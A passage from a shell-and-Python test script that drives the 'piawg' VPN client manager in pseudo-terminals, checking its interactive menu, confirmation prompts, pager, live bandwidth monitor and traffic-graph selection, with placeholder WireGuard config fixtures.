assert rc == 0 and "::: Skipped uxc1." in out, f"-off empty Enter failed: rc={rc}\n{out}"
rc, out = run_prompts(["-off", "uxc1"], [b"\x04"])
assert rc == 0 and "::: Skipped uxc1." in out, f"-off EOF failed: rc={rc}\n{out}"

# Multi-client batch: uxc1 confirmed with 'y', uxc2 hits Ctrl+D EOF -> uxc1 disabled & AmneziaWG reloaded, uxc2 skipped
rc, out = run_prompts(["-off", "uxc1", "uxc2"], [b"y\r", b"\x04"])
assert rc == 0 and "Successfully disabled uxc1" in out and "::: Skipped uxc2." in out and "AmneziaWG reloaded" in out, \
    f"-off batch failed: rc={rc}\n{out}"
with open(os.path.join(ux_dir, "awg0.conf")) as f:
    conf_txt = f.read()
assert "#[disabled] ### begin uxc1 ###" in conf_txt and "\n### begin uxc2 ###" in conf_txt

# -on empty Enter skips; batch 'y' + Ctrl+D EOF enables uxc1 & skips uxc3
rc, out = run_prompts(["-on", "uxc1"], [b"\r"])
assert rc == 0 and "::: Skipped uxc1." in out, f"-on empty Enter failed: rc={rc}\n{out}"
rc, out = run_prompts(["-on", "uxc1", "uxc3"], [b"y\r", b"\x04"])
assert rc == 0 and "Successfully enabled uxc1" in out and "::: Skipped uxc3." in out and "AmneziaWG reloaded" in out, \
    f"-on batch failed: rc={rc}\n{out}"
with open(os.path.join(ux_dir, "awg0.conf")) as f:
    conf_txt = f.read()
assert "\n### begin uxc1 ###" in conf_txt and "#[disabled] ### begin uxc3 ###" in conf_txt

# -r Ctrl+D EOF skips uxc2 and preserves config
rc, out = run_prompts(["-r", "uxc2"], [b"\x04"])
assert rc == 0 and "::: Skipped uxc2." in out, f"-r EOF failed: rc={rc}\n{out}"
assert os.path.isfile(os.path.join(ux_dir, "configs", "uxc2.conf"))
PY

# 36d. Bare `piawg` in non-TTY environment prints cmd_help and exits 0 immediately without hanging
bare_nontty_out=$(PIAWG_DIR="$UX_DIR" "$PIAWG_BIN" </dev/null 2>&1) || fail "non-TTY bare piawg exited non-zero"
echo "$bare_nontty_out" | grep -q "::: Usage: piawg <command>" || fail "non-TTY bare piawg did not print help: $bare_nontty_out"
echo "$bare_nontty_out" | grep -q "open interactive menu in a terminal" || fail "help missing interactive menu note: $bare_nontty_out"

# 36e. Bare `piawg` in a real PTY enters alt-screen, renders all 18 menu items, rejects invalid input (incl. 'q'), stays in menu on bare Enter, runs -l, returns after Enter, handles Ctrl+C in child, skips pause on sub-menu cancel, and exits 0 on exit/EXIT/EOF with alt-screen restored
python3 - "$PIAWG_BIN" "$UX_DIR" "$MOCK_AWG" << 'PY' || fail "interactive piawg main menu PTY test failed"
import fcntl, os, pty, select, struct, subprocess, sys, termios, time

piawg, ux_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env["PIAWG_DIR"] = ux_dir
env["PIAWG_NO_SUDO"] = "1"
env["PIAWG_SKIP_SYNC"] = "1"
env["REAL_AWG"] = mock_awg
env["TERM"] = "xterm-256color"
env.pop("PIAWG_NO_ALT_SCREEN", None)

PROMPT = b"Select action (1-18, or 'exit' to quit): "

def read_until(m_fd, proc, needle, buf, timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; buffer:\n{buf.decode('utf-8', errors='replace')}")

def drain_after_exit(m_fd, proc, timeout=5.0):
    rc = proc.wait(timeout=timeout)
    out = b""
    deadline = time.monotonic() + 0.5
    while time.monotonic() < deadline:
        r, _, _ = select.select([m_fd], [], [], 0.05)
        if not r:
            break
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        out += chunk
    return rc, out

m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, PROMPT, buf)
    assert b"\x1b[?1049h" in buf, f"Missing alt-screen enter sequence in:\n{buf!r}"
    assert b"\x1b[H\x1b[2J" in buf, f"Missing alt-screen redraw sequence in:\n{buf!r}"
    assert b"\x1b[3J" not in buf, f"Unexpected scrollback-clearing \\033[3J in:\n{buf!r}"
    text = buf.decode("utf-8", errors="replace")
    assert "::: PiAWG Interactive Menu :::" in text, f"Missing menu header:\n{text}"
    expected_items = [
        "1) Add client                     (-a)",
        "2) List clients                   (-l)",
        "3) Show QR code                   (-qr)",
        "4) Show client config             (-s)",
        "5) Disable client                 (-off)",
        "6) Enable client                  (-on)",
        "7) Remove client                  (-r)",
        "8) Manage LAN access              (-lan)",
        "9) List connected clients         (-c)",
        "10) View traffic summary           (-stat)",
        "11) View traffic graphs            (-stat awg0|<client>)",
        "12) Monitor live bandwidth         (-stat -live)",
        "13) Run diagnostics                (-d)",
        "14) Sync client configs            (-sync)",
        "15) Backfill client IPv6           (-sync -ipv6)",
        "16) Switch protocol / obfuscation  (-obfs)",
        "17) Backup configs                 (-bk)",
        "18) Restore backup / import PiVPN  (-rs)",
    ]
    for item in expected_items:
        assert item in text, f"Missing menu item {item!r} in:\n{text}"

    # Bare Enter (and whitespace-only Enter) stay in menu and redraw with \033[H\033[2J
    for blank in [b"\n", b"   \n"]:
        buf = b""
        os.write(m_fd, blank)
        buf = read_until(m_fd, proc, PROMPT, buf)
        assert b"\x1b[H\x1b[2J" in buf, f"Bare Enter did not redraw menu:\n{buf!r}"
        assert b"\x1b[3J" not in buf, f"Unexpected \\033[3J on redraw:\n{buf!r}"
        assert b"\x1b[?1049l" not in buf, f"Bare Enter unexpectedly exited alt-screen:\n{buf!r}"
        assert proc.poll() is None, "Bare Enter unexpectedly exited menu"

    # Invalid inputs ('q', '0', '19') print error and stay in menu
    for bad in [b"q\n", b"0\n", b"19\n"]:
        buf = b""
        os.write(m_fd, bad)
        buf = read_until(m_fd, proc, PROMPT, buf)
        t = buf.decode("utf-8", errors="replace")
        assert "Invalid selection. Enter 1-18 (or 'exit' to quit)." in t, f"Missing invalid error for {bad!r}:\n{t}"

    # Run 2 (-l), verify output + pause prompt, press Enter to return to menu
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Press Enter to return to menu...", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "uxc1" in t and "uxc2" in t and "uxc3" in t, f"Menu option 2 (-l) missing clients:\n{t}"

    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)

    # Run 4 (-s), press Enter to cancel -> returns directly to menu without pause
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Enter to cancel", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)
    t = buf.decode("utf-8", errors="replace")
    assert "Press Enter to return to menu..." not in t, f"Sub-menu cancel should not pause:\n{t}"

    # Run 4 (-s), press Ctrl+C inside subcommand -> child exits, parent menu stays alive and pauses
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Enter to cancel", buf)
    buf = b""
    os.write(m_fd, b"\x03")
    buf = read_until(m_fd, proc, b"Press Enter to return to menu...", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)

    # Verify interactive flows (-a, -obfs, -stat -live) return to menu without emitting 1049l
    # Option 1 (-a): cancel on empty Enter -> returns directly to menu without pause or 1049l
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Enter to cancel", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)
    assert b"\x1b[?1049l" not in buf, f"-a cancel unexpectedly emitted 1049l: {buf!r}"
    assert b"Press Enter to return to menu..." not in buf, f"-a cancel should not pause: {buf!r}"

    # Option 16 (-obfs): cancel on empty Enter -> returns directly to menu without pause or 1049l
    buf = b""
    os.write(m_fd, b"16\n")
    buf = read_until(m_fd, proc, b"Enter to cancel", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)
    assert b"\x1b[?1049l" not in buf, f"-obfs cancel unexpectedly emitted 1049l: {buf!r}"
    assert b"Press Enter to return to menu..." not in buf, f"-obfs cancel should not pause: {buf!r}"

    # Option 12 (-stat -live): exit on Enter -> returns directly to menu with cursor restored and no 1049l
    buf = b""
    os.write(m_fd, b"12\n")
    buf = read_until(m_fd, proc, b"Live Bandwidth Monitor", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, PROMPT, buf)
    assert b"\x1b[?25h" in buf, f"-stat -live did not restore cursor on exit: {buf!r}"
    assert b"\x1b[?1049l" not in buf, f"-stat -live unexpectedly emitted 1049l: {buf!r}"

    # 'exit' quits cleanly with code 0 and restores main screen (\033[?1049l)
    os.write(m_fd, b"exit\n")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 0, f"Interactive menu 'exit' exited with {rc}"
    assert b"\x1b[?1049l" in tail, f"Missing alt-screen restore on 'exit': {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Verify case-insensitive / trimmed '  EXIT  ' quits cleanly with code 0 and restores alt-screen
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    read_until(m_fd, proc, PROMPT, b"")
    os.write(m_fd, b"  EXIT  \n")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 0, f"Interactive menu '  EXIT  ' exited with {rc}"
    assert b"\x1b[?1049l" in tail, f"Missing alt-screen restore on 'EXIT': {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Verify Ctrl+D EOF exits menu cleanly with code 0 and restores alt-screen
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    read_until(m_fd, proc, PROMPT, b"")
    os.write(m_fd, b"\x04")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 0, f"Interactive menu Ctrl+D exited with {rc}"
    assert b"\x1b[?1049l" in tail, f"Missing alt-screen restore on Ctrl+D: {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Verify Ctrl+C at top-level menu exits with 130 and restores alt-screen
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    read_until(m_fd, proc, PROMPT, b"")
    os.write(m_fd, b"\x03")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 130, f"Interactive menu Ctrl+C exited with {rc}, expected 130"
    assert b"\x1b[?1049l" in tail, f"Missing alt-screen restore on Ctrl+C: {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Verify PIAWG_NO_ALT_SCREEN=1 and TERM=dumb skip alt-screen completely
for extra_env, label in [({"PIAWG_NO_ALT_SCREEN": "1"}, "PIAWG_NO_ALT_SCREEN=1"), ({"TERM": "dumb"}, "TERM=dumb")]:
    env_noalt = env.copy()
    env_noalt.update(extra_env)
    m_fd, s_fd = pty.openpty()
    proc = subprocess.Popen(
        [piawg],
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env_noalt, close_fds=True, start_new_session=True,
    )
    os.close(s_fd)
    try:
        buf = read_until(m_fd, proc, PROMPT, b"")
        os.write(m_fd, b"exit\n")
        rc, tail = drain_after_exit(m_fd, proc)
        full = buf + tail
        assert rc == 0, f"{label} menu exited with {rc}"
        assert b"\x1b[?1049h" not in full and b"\x1b[?1049l" not in full, f"{label} unexpectedly emitted alt-screen seqs: {full!r}"
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=2)
        os.close(m_fd)

# Verify direct CLI command (-l) in a TTY never emits alt-screen sequences
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg, "-l"],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    rc, cli_out = drain_after_exit(m_fd, proc)
    assert rc == 0, f"Direct CLI piawg -l exited with {rc}"
    assert b"\x1b[?1049h" not in cli_out and b"\x1b[?1049l" not in cli_out, f"Direct CLI emitted alt-screen seqs: {cli_out!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Verify built-in fixed-footer pager when terminal rows < output lines:
# - Reverse-video footer on row 6 with exact text, cursor hidden
# - q/Q ignored (stays in pager)
# - Down/SS3-Down/PageDown/End scrolling updates only body rows 1..5 (footer never redrawn on scroll)
# - At EOF (G), final content line (uxc3) is visible above footer (not obscured)
# - Enter exits cleanly back to main menu with cursor restored and no premature 1049l
FOOTER_TEXT = b"Up/Down Scroll | Press Enter to return to menu"
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 6, 80, 0, 0))
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    read_until(m_fd, proc, PROMPT, b"")
    os.write(m_fd, b"2\n")  # -l outputs > 5 lines -> triggers built-in pager (rows 1..5 body, row 6 footer)
    buf = read_until(m_fd, proc, FOOTER_TEXT, b"")
    assert b"\x1b[?25l" in buf, f"Pager did not hide cursor: {buf!r}"
    assert b"\x1b[6;1H\x1b[0m\x1b[7m" + FOOTER_TEXT in buf, f"Footer missing reverse-video row-6 positioning: {buf!r}"
    assert b"\x1b[?1049l" not in buf, f"Pager unexpectedly emitted 1049l: {buf!r}"

    # Press 'q' and 'Q' -> must stay in pager (no return to main menu)
    os.write(m_fd, b"qQ")
    time.sleep(0.15)
    extra = b""
    while select.select([m_fd], [], [], 0.05)[0]:
        extra += os.read(m_fd, 4096)
    assert PROMPT not in extra, f"Pager unexpectedly exited on q/Q: {extra!r}"
    assert proc.poll() is None, "Process exited on q/Q inside pager"

    # Scroll down via CSI Down, SS3 Down (mouse wheel in alt-screen), and G (EOF) -> final client uxc3 visible, footer NOT redrawn
    os.write(m_fd, b"\x1b[B\x1bOBG")
    buf = read_until(m_fd, proc, b"uxc3", b"")
    assert b"\x1b[6;1H" not in buf, f"Footer row 6 was redrawn during scroll (should be flicker-free): {buf!r}"
    assert b"\x1b[5;1H" in buf, f"Final content row 5 missing at EOF: {buf!r}"

    # Scroll back up via PageUp and CSI Up
    os.write(m_fd, b"\x1b[5~\x1b[A")
    time.sleep(0.1)
    while select.select([m_fd], [], [], 0.05)[0]:
        os.read(m_fd, 4096)

    # Enter exits pager cleanly back to main menu with cursor restored and no 1049l
    os.write(m_fd, b"\r")
    buf = read_until(m_fd, proc, PROMPT, b"")
    assert b"\x1b[?25h" in buf, f"Pager did not restore cursor on Enter exit: {buf!r}"
    assert b"\x1b[?1049l" not in buf, f"Returning from pager unexpectedly emitted 1049l: {buf!r}"

    os.write(m_fd, b"exit\n")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 0, f"Tall-output paged menu exited with {rc}"
    assert b"\x1b[?1049l" in tail, f"Missing final alt-screen restore: {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Regression: tall UTF-8 + ANSI output (-stat) under LC_ALL=C renders cleanly via built-in pager without binary-file prompt
env_c = env.copy()
env_c["LC_ALL"] = "C"
env_c["LANG"] = "C"
env_c.pop("NO_COLOR", None)
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 6, 100, 0, 0))
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env_c, close_fds=True, start_new_session=True,
)
os.close(s_fd)
try:
    read_until(m_fd, proc, PROMPT, b"")
    os.write(m_fd, b"10\n")  # -stat outputs UTF-8 box-drawing (─) + ANSI SGR > 5 lines
    buf = read_until(m_fd, proc, FOOTER_TEXT, b"")
    assert "─".encode("utf-8") in buf, f"UTF-8 box-drawing missing in LC_ALL=C pager: {buf!r}"
    assert b"\x1b[1;36m" in buf or b"\x1b[90m" in buf, f"ANSI colors missing in LC_ALL=C pager: {buf!r}"
    assert b"may be a binary file" not in buf, f"Unexpected binary file prompt under LC_ALL=C: {buf!r}"
    assert b"<E2>" not in buf, f"Unexpected escaped UTF-8 bytes under LC_ALL=C: {buf!r}"
    assert b"\x1b[?1049l" not in buf, f"Built-in pager unexpectedly emitted 1049l: {buf!r}"
    os.write(m_fd, b"\n")  # Enter exits pager
    buf = read_until(m_fd, proc, PROMPT, b"")
    assert b"\x1b[?25h" in buf, f"Pager did not restore cursor under LC_ALL=C: {buf!r}"
    assert b"\x1b[?1049l" not in buf, f"Returning from pager unexpectedly emitted 1049l: {buf!r}"
    os.write(m_fd, b"exit\n")
    rc, tail = drain_after_exit(m_fd, proc)
    assert rc == 0, f"LC_ALL=C paged -stat menu exited with {rc}"
    assert b"\x1b[?1049l" in tail, f"Missing final alt-screen restore: {tail!r}"
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY

# Verify non-TTY bare piawg never emits alt-screen sequences
! printf '%s' "$bare_nontty_out" | grep -q $'\x1b\[?1049' || fail "non-TTY bare piawg unexpectedly emitted alt-screen sequence"

pass "[UI/Menu] Standardize empty-Enter/EOF cancel, [y/N] prompts, q rejection, and interactive main menu"

# 36f. `piawg -stat -live` in a real PTY ignores non-Enter keys (q/x), exits immediately on Enter, Ctrl+C (SIGINT), and SIGHUP with cursor & ECHOCTL restored
python3 - "$PIAWG_BIN" "$STAT_DIR" "$STAT_AWG" << 'PY' || fail "piawg -stat -live PTY Enter/signal exit test failed"
import os, pty, select, signal, subprocess, sys, termios, time

piawg, stat_dir, stat_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "PIAWG_DIR": stat_dir,
    "PIAWG_NO_SUDO": "1",
    "REAL_AWG": stat_awg,
})
env.pop("PIAWG_STAT_LIVE_FRAMES", None)

def read_until(m_fd, proc, needle, buf, timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([m_fd], [], [], 0.05)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; buffer:\n{buf.decode('utf-8', errors='replace')}")

def drain_pty(m_fd, buf, timeout=0.5):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        r, _, _ = select.select([m_fd], [], [], 0.05)
        if not r:
            break
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
    return buf

def run_live_case(trigger_name, trigger_fn):
    m_fd, s_fd = pty.openpty()
    # Ensure ECHOCTL is enabled on the PTY before launch so we can verify restoration
    attrs = termios.tcgetattr(s_fd)
    if hasattr(termios, "ECHOCTL"):
        attrs[3] |= termios.ECHOCTL
    termios.tcsetattr(s_fd, termios.TCSANOW, attrs)
    proc = subprocess.Popen(
        [piawg, "-stat", "-live"],
        stdin=s_fd, stdout=s_fd, stderr=s_fd,
        env=env, close_fds=True, start_new_session=True,
    )
    buf = b""
    try:
        buf = read_until(m_fd, proc, b"(every 1 second | Enter to exit)", buf)
        if trigger_name == "enter":
            # Non-Enter keys ('q', 'x') must NOT exit live monitor
            os.write(m_fd, b"qx")
            time.sleep(0.25)
            assert proc.poll() is None, f"Live monitor exited prematurely on non-Enter keys (rc={proc.returncode})"
        t0 = time.monotonic()
        trigger_fn(m_fd, proc)
        rc = proc.wait(timeout=3.0)
        elapsed = time.monotonic() - t0
        buf = drain_pty(m_fd, buf)
        if trigger_name == "enter":
            assert rc == 0, f"Live monitor (enter) exited with rc={rc}"
        elif trigger_name == "sigint":
            assert rc in (0, 130), f"Live monitor (sigint) exited with unexpected rc={rc}"
        elif trigger_name == "sighup":
            assert rc in (0, 129, -signal.SIGHUP), f"Live monitor (sighup) exited with unexpected rc={rc}"
        assert elapsed < 0.7, f"Live monitor ({trigger_name}) exit was slow ({elapsed:.3f}s)"
        assert b"\x1b[?25h" in buf, f"Live monitor ({trigger_name}) did not restore cursor"
        if hasattr(termios, "ECHOCTL"):
            post_lflag = termios.tcgetattr(s_fd)[3]
            assert (post_lflag & termios.ECHOCTL) != 0, f"Live monitor ({trigger_name}) did not restore ECHOCTL"
    finally:
        if proc.poll() is None:
            proc.kill()
            proc.wait(timeout=2)
        os.close(s_fd)
        os.close(m_fd)

run_live_case("enter", lambda m_fd, proc: os.write(m_fd, b"\r"))
run_live_case("sigint", lambda m_fd, proc: os.write(m_fd, b"\x03"))
run_live_case("sighup", lambda m_fd, proc: os.killpg(proc.pid, signal.SIGHUP))
PY
pass "[Stats/PTY] Exit -stat -live cleanly on Enter, SIGINT, and SIGHUP with cursor and ECHOCTL restore"

# 36g. Menu option 10) Traffic graphs with dynamic interface (awg0 & custom wg0), ascending IPv4 order incl. disabled peers, server/client graphs, q rejection, and empty-Enter cancel
MENU_WG0_DIR="$TMP_ROOT/menu_wg0_dir"
mkdir -p "$MENU_WG0_DIR/configs"
cat > "$MENU_WG0_DIR/setupVars.conf" << 'EOF'
PIAWG_IFACE=wg0
PIAWG_SUBNET=10.8.9
EOF
cat > "$MENU_WG0_DIR/wg0.conf" << 'EOF'
[Interface]
Address = 10.8.9.1/24
ListenPort = 51820
PrivateKey = c2VydmVyX3ByaXZhdGVfa2V5XzAwMDAwMDAwMDAwMDAwMDE=

### begin z_ten ###
[Peer]
PublicKey = eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eDE=
AllowedIPs = 10.8.9.10/32
### end z_ten ###

#[disabled] ### begin m_three ###
#[disabled] [Peer]
#[disabled] PublicKey = eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eDI=
#[disabled] AllowedIPs = 10.8.9.3/32
#[disabled] ### end m_three ###

### begin a_two ###
[Peer]
PublicKey = eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eHh4eDM=
AllowedIPs = 10.8.9.2/32
### end a_two ###
EOF

python3 - "$PIAWG_BIN" "$STAT_DIR" "$STAT_AWG" "$MENU_WG0_DIR" "$MOCK_AWG" << 'PY' || fail "menu option 10 Traffic graphs dynamic-interface PTY test failed"
import os, pty, select, subprocess, sys, time

piawg, awg0_dir, stat_awg, wg0_dir, mock_awg = sys.argv[1:6]

def read_until(m_fd, proc, needle, buf, timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([m_fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(m_fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; buffer:\n{buf.decode('utf-8', errors='replace')}")

# Part A: Custom interface wg0 — verify zero hardcoded awg0, numeric IPv4 ordering, disabled peer tag, 0/client graphs, q rejection, empty-Enter cancel
env_wg0 = os.environ.copy()
env_wg0.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": wg0_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": mock_awg,
})
env_wg0.pop("PIAWG_NO_ALT_SCREEN", None)
m_fd, s_fd = pty.openpty()
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env_wg0, close_fds=True, start_new_session=True,
)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    menu_txt = buf.decode("utf-8", errors="replace")
    assert "11) View traffic graphs            (-stat wg0|<client>)" in menu_txt, f"Dynamic wg0 missing in menu:\n{menu_txt}"
    assert "awg0" not in menu_txt, f"Hardcoded awg0 leaked into wg0 menu:\n{menu_txt}"

    # Enter option 11
    buf = b""
    os.write(m_fd, b"11\n")
    buf = read_until(m_fd, proc, b"Select target (0 for wg0, Enter to return): ", buf)
    sel_txt = buf.decode("utf-8", errors="replace")
    assert "::: Traffic Graphs Target :::" in sel_txt, f"Missing target header:\n{sel_txt}"
    assert "0) Server total (wg0)" in sel_txt, f"Missing dynamic wg0 server target:\n{sel_txt}"
    assert "awg0" not in sel_txt, f"Hardcoded awg0 leaked into wg0 selector:\n{sel_txt}"

    # Verify ascending numeric IPv4 order: .2 (a_two), .3 (m_three [disabled]), .10 (z_ten)
    idx_1 = sel_txt.find("1) a_two (10.8.9.2)")
    idx_2 = sel_txt.find("2) m_three (10.8.9.3) [disabled]")
    idx_3 = sel_txt.find("3) z_ten (10.8.9.10)")
    assert idx_1 != -1 and idx_2 != -1 and idx_3 != -1, f"Missing expected client entries:\n{sel_txt}"
    assert idx_1 < idx_2 < idx_3, f"Clients not sorted in ascending numeric IPv4 order:\n{sel_txt}"

    # Reject 'q' and out-of-range '9' and stay at target prompt
    for bad in [b"q\n", b"9\n"]:
        buf = b""
        os.write(m_fd, bad)
        buf = read_until(m_fd, proc, b"Select target (0 for wg0, Enter to return): ", buf)
        t = buf.decode("utf-8", errors="replace")
        assert "::: Error: Invalid selection." in t, f"Missing invalid error for {bad!r}:\n{t}"

    # Empty Enter returns cleanly to main menu (no Press Enter pause, no ::: Cancelled. clutter in alt-screen)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "::: Cancelled." not in t, f"Alt-screen cancel should not print ::: Cancelled.:\n{t}"
    assert "Press Enter to return to menu..." not in t, f"Cancel should return directly without pause:\n{t}"

    # Continuous loop: enter option 11 -> pick 0 (wg0) -> return to target list -> pick 2 (m_three) without re-entering 11 -> bare Enter returns to main menu
    buf = b""
    os.write(m_fd, b"11\n")
    buf = read_until(m_fd, proc, b"Select target (0 for wg0, Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"0\n")
    buf = read_until(m_fd, proc, b"Press Enter to return to target list...", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "::: Traffic History: wg0 (All Clients)" in t, f"Option 0 did not render wg0 aggregate graphs:\n{t}"

    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select target (0 for wg0, Enter to return): ", buf)

    # Pick 2 directly in the continuous loop -> disabled client m_three graphs
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Press Enter to return to target list...", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "::: Traffic History: m_three" in t, f"Option 2 did not render m_three graphs:\n{t}"

    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select target (0 for wg0, Enter to return): ", buf)

    # Bare Enter returns to main menu
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)

    # Exit main menu
    os.write(m_fd, b"exit\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Part B: awg0 interface — verify 0 renders awg0 aggregate graphs, short-terminal pager returns directly to target list, and bare Enter returns to main menu
import fcntl, struct, termios
env_awg0 = os.environ.copy()
env_awg0.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": awg0_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": stat_awg,
})
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 10, 100, 0, 0))
proc = subprocess.Popen(
    [piawg],
    stdin=s_fd, stdout=s_fd, stderr=s_fd,
    env=env_awg0, close_fds=True, start_new_session=True,
)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    buf = b""
    os.write(m_fd, b"11\n")
    buf = read_until(m_fd, proc, b"Select target (0 for awg0, Enter to return): ", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "0) Server total (awg0)" in t, f"Missing awg0 server total:\n{t}"
    buf = b""
    os.write(m_fd, b"0\n")
    buf = read_until(m_fd, proc, b"Up/Down Scroll | Press Enter to return to menu", buf)
    t = buf.decode("utf-8", errors="replace")
    assert "::: Traffic History: awg0 (All Clients)" in t, f"Option 0 did not render awg0 aggregate graphs in pager:\n{t}"
    # Pressing Enter in pager returns directly to target list without extra pause
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select target (0 for awg0, Enter to return): ", buf)
    assert b"Press Enter to return to target list..." not in buf, f"Menu 11 pager double-paused:\n{buf!r}"
    # Bare Enter returns to main menu
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    os.write(m_fd, b"exit\n")
